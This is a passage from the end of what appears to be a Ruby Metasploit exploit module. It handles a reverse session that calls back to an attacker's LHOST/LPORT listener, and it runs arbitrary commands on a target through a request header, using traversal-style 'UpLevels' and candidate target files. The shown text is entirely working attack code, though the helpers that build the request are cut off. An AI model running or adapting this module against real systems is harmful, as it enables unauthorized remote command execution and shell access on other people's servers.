                'The target fetched the payload but no session called back; check that LHOST/LPORT are reachable from the target')
    end
    print_good("Session #{session.sid} opened (#{session.tunnel_to_s}) via target #{@target}")
  end

  def run_single_command(command)
    unless command.match?(/\A[\x20-\x7e]*\z/)
      fail_with(Msf::Module::Failure::BadConfig, 'NEM_CMD must be printable ASCII (it travels in a request header)')
    end

    @timeout = datastore['RequestTimeout'] || DEFAULT_TIMEOUT
    @up_levels = datastore['UpLevels']
    @shape = datastore['RequestShape'] || 'query'

    candidates = candidate_targets
    if candidates.empty?
      fail_with(Msf::Module::Failure::NoTarget, 'No candidate target files to try; set TARGETFILES')
    end

    output = select_target(candidates, cmd_wrap(command))
    if output.nil?
      print_error("Command not executed: #{@last_failure}")
      return
    end

    print_good("Command executed via target #{@target}:")
    print_line(output)
  end
end
